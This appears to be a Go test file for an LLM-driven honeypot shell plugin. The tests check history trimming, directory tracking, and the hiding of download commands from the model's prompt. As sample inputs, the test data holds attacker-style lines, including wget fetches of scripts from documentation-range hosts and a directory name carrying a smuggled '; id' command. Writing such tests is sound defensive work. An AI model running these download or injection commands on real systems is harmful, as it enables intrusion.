package plugins

import (
	"context"
	"fmt"
	"regexp"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/harperaa/gideon/v3/internal/parser"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"
)

func exchangeOf(command, output string) []Message {
	return []Message{{Role: USER.String(), Content: command}, {Role: ASSISTANT.String(), Content: output}}
}

func sizeOf(messages []Message) int {
	size := 0
	for _, m := range messages {
		size += len(m.Content)
	}
	return size
}

// talk sends commands in one session and returns what the model got last.
func talk(t *testing.T, model *fakeModel, answers *ShellAnswers, svc parser.GideonServiceConfiguration, commands ...string) []Message {
	t.Helper()
	var history []Message
	for _, command := range commands {
		index := slices.IndexFunc(svc.Commands, func(rule parser.Command) bool { return rule.Regex.MatchString(command) })
		require.GreaterOrEqual(t, index, 0, command)
		output, _ := answers.Reply(context.Background(), svc.Commands[index], command, history)
		history = append(history, exchangeOf(command, output)...)
	}
	model.mu.Lock()
	defer model.mu.Unlock()
	require.NotEmpty(t, model.prompts)
	return model.prompts[len(model.prompts)-1]
}

func TestRecentExchanges(t *testing.T) {
	assert.Empty(t, recentExchanges(nil))
	assert.Empty(t, recentExchanges([]Message{{Role: ASSISTANT.String(), Content: "a"}}))

	var history []Message
	for i := range 80 {
		history = append(history, exchangeOf(fmt.Sprint("echo ", i), fmt.Sprint(i))...)
	}
	recent := recentExchanges(history)
	require.Len(t, recent, maxHistoryMessages/2)
	assert.Equal(t, "echo 30", recent[0][0].Content)
	assert.Equal(t, "79", recent[49][1].Content)

	// The window can start in the middle of an exchange, which is then left out.
	recent = recentExchanges(append(history, Message{Role: USER.String(), Content: "last"}))
	require.Len(t, recent, maxHistoryMessages/2)
	assert.Equal(t, "echo 31", recent[0][0].Content)

	// Only one that is too large on its own is skipped.
	huge := strings.Repeat("x", maxHistoryBytes)
	half := strings.Repeat("y", maxHistoryBytes/2-10)
	recent = recentExchanges(slices.Concat(exchangeOf("one", half), exchangeOf("two", half), exchangeOf("three", huge), exchangeOf("four", half)))
	require.Len(t, recent, 2)
	assert.Equal(t, "two", recent[0][0].Content)
	assert.Equal(t, "four", recent[1][0].Content)
}

// The work for one command does not depend on the length of the session.
func TestModelHistory_Bounded(t *testing.T) {
	_, svc := llmShell(t)
	for _, addresses := range []int{1, 10} {
		var history []Message
		for i := range 5000 {
			command := "wget"
			for j := range addresses {
				command += fmt.Sprintf(" http://192.0.2.%d/%d.bin", j, i*addresses+j)
			}
			history = append(history, exchangeOf(command, "saved")...)
			history = append(history, exchangeOf("echo "+strings.Repeat("long ", 400)+"http://192.0.2.200/other", "long")...)
			history = append(history, exchangeOf(fmt.Sprint("echo plain", i), "plain")...)
		}
		before := slices.Clone(history)
		for _, tt := range []struct {
			protocol    string
			interactive bool
		}{{"ssh", false}, {"ssh", true}, {"telnet", true}} {
			answers := NewShellAnswers(svc, tt.protocol, "192.0.2.90", "root", tt.interactive)
			started := time.Now()
			for range 3 {
				kept := answers.modelHistory(history)
				assert.NotEmpty(t, kept)
				assert.LessOrEqual(t, len(kept), maxHistoryMessages)
				assert.LessOrEqual(t, sizeOf(kept), maxHistoryBytes)
				assert.LessOrEqual(t, answers.searched, maxSources*maxHistoryBytes)
				assert.LessOrEqual(t, len(answers.commands), maxHistoryMessages/2, "nothing looks at the others")
				assert.EqualValues(t, len(answers.commands), answers.uses, "each is worked out once")
				text := fmt.Sprint(kept)
				assert.NotContains(t, text, "wget")
				assert.Contains(t, text, "echo plain4999")
				assert.Equal(t, addresses == 1, strings.Contains(text, "192.0.2.200"), "with too many URLs, no address is left")
			}
			assert.Less(t, time.Since(started), 5*time.Second)
		}
		assert.Equal(t, before, history)
	}
}

func TestShellAnswers_Remembered(t *testing.T) {
	_, svc := llmShell(t)
	answers := NewShellAnswers(svc, "ssh", "192.0.2.91", "root", true)
	for i := range 3 * maxRemembered {
		answers.Unmatched(fmt.Sprint("echo ", i))
		answers.Unmatched("whoami")
	}
	assert.Len(t, answers.commands, maxRemembered)
	assert.Contains(t, answers.commands, "whoami")
	assert.Contains(t, answers.commands, fmt.Sprint("echo ", 3*maxRemembered-1))
	assert.NotContains(t, answers.commands, "echo 0")
}

// The prompt and the model agree about the directory.
func TestShellAnswers_ModelDirectory(t *testing.T) {
	const download = "wget http://192.0.2.10/a.sh"
	model, svc := llmShell(t)
	model.set("model-answer", false)
	svc.Commands = slices.Concat([]parser.Command{{Regex: regexp.MustCompile(`^cd "/srv`)}}, svc.Commands)
	long := []string{"cd /tmp"}
	for i := range maxHistoryMessages {
		long = append(long, fmt.Sprint("echo ", i))
	}
	for i, tt := range []struct {
		name     string
		commands []string
		want     string
	}{
		{"same line", []string{"cd /tmp && " + download}, "cd /tmp\nls -la"},
		{"cut off", long, "cd /tmp\nls -la"},
		{"already told", []string{"cd /tmp"}, "cd /tmp\nls -la"},
		{"home", []string{download}, "ls -la"},
		{"home again", []string{"cd /tmp", "cd /root && " + download}, "cd /tmp\ncd\nls -la"},
		{"unusual name", []string{`cd "/srv/it's here; id"`, download}, "cd \"/srv/it's here; id\"\n" + `cd '/srv/it'\''s here; id'` + "\nls -la"},
	} {
		for j, protocol := range []string{"ssh", "telnet"} {
			calls := model.calls()
			answers := NewShellAnswers(svc, protocol, fmt.Sprintf("192.0.2.%d", 100+2*i+j), "root", true)
			got := talk(t, model, answers, svc, append(slices.Clone(tt.commands), "ls -la")...)
			assert.Equal(t, calls+1, model.calls(), tt.name)
			assert.Equal(t, tt.want, got[len(got)-1].Content, tt.name)
			for _, hidden := range []string{"wget", "192.0.2.10/a.sh"} {
				assert.NotContains(t, fmt.Sprint(got), hidden, tt.name)
			}
		}
	}

	// A single command starts in the home directory.
	answers := NewShellAnswers(svc, "ssh", "192.0.2.130", "root", false)
	answers.Reply(context.Background(), svc.Commands[1], "ls -la", exchangeOf("cd /tmp && "+download, ""))
	assert.Equal(t, "ls -la", model.prompts[len(model.prompts)-1][3].Content)
}

func TestShowsSource(t *testing.T) {
	for _, tt := range []struct {
		text, source string
		want         bool
	}{
		{"ping 192.0.2.10", "192.0.2.1", false}, {"ping 192.0.2.1", "192.0.2.1", true}, {"to 192.0.2.1.", "192.0.2.1", true},
		{"http://192.0.2.1:8080/x", "192.0.2.1", true}, {"1192.0.2.1", "192.0.2.1", false}, {"http://192.0.2.1/a.sh'", "192.0.2.1/a.sh", true},
		{"192.0.2.1/a.shx", "192.0.2.1/a.sh", false}, {"192.0.2.10 and 192.0.2.1", "192.0.2.1", true}, {"", "192.0.2.1", false},
		{"not.files.example/a", "files.example/a", false}, {strings.Repeat("192.0.2.10 ", maxPartialFinds), "192.0.2.1", true},
	} {
		assert.Equal(t, tt.want, showsSource(tt.text, tt.source), "%.40s: %s", tt.text, tt.source)
	}
}
